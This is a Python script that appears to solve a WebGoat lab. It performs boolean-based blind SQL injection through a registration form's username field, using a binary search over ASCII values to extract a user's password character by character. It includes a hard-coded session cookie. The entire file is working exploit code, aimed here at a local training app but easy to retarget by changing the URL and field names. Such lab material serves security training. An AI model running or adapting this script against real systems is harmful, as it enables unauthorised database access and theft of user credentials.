import requests
import sys

url = "http://127.0.0.1:8080/WebGoat/SqlInjectionAdvanced/register"

headers = {
    "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
    "X-Requested-With": "XMLHttpRequest",
    "Origin": "http://127.0.0.1:8080",
    "Referer": "http://127.0.0.1:8080/WebGoat/start.mvc?username=artemon",
}

cookies = {
    "JSESSIONID": "CE04966155F911A2D9ED80637C977427",
    "hijack_cookie": "8523800661484016214-1796758552517",
}


def is_true_condition(sql_condition: str) -> bool:
    payload = f"tom' AND {sql_condition} -- "
    data = {
        "username_reg": payload,
        "email_reg": "test@gmail.com",
        "password_reg": "123456",
        "confirm_password_reg": "123456",
    }
    resp = requests.put(url, headers=headers, cookies=cookies, data=data, timeout=10)
    return "already exists" in resp.text.lower()

def extract_char(pos: int, low: int = 32, high: int = 126) -> str:
    while low < high:
        mid = (low + high) // 2
        if is_true_condition(f"ASCII(SUBSTRING(password, {pos}, 1)) > {mid}"):
            low = mid + 1
        else:
            high = mid
    return chr(low)

def password_brute_force(num_of_char: int) -> str:
    chars = []
    for i in range(1, num_of_char + 1):
        ch = extract_char(i)
        chars.append(ch)
        print(f"[{i}/{num_of_char}] -> {ch} (ASCII {ord(ch)})")
    return "".join(chars)


if __name__ == "__main__":
    if len(sys.argv) > 1:
        try:
            length = int(sys.argv[1])
        except ValueError:
            print("Помилка: довжина пароля має бути цілим числом.")
            sys.exit(1)

        password = password_brute_force(length)
        print("Знайдений пароль:", password)
    else:
        print("Помилка: вкажіть довжину пароля під час запуску скрипта.")
        
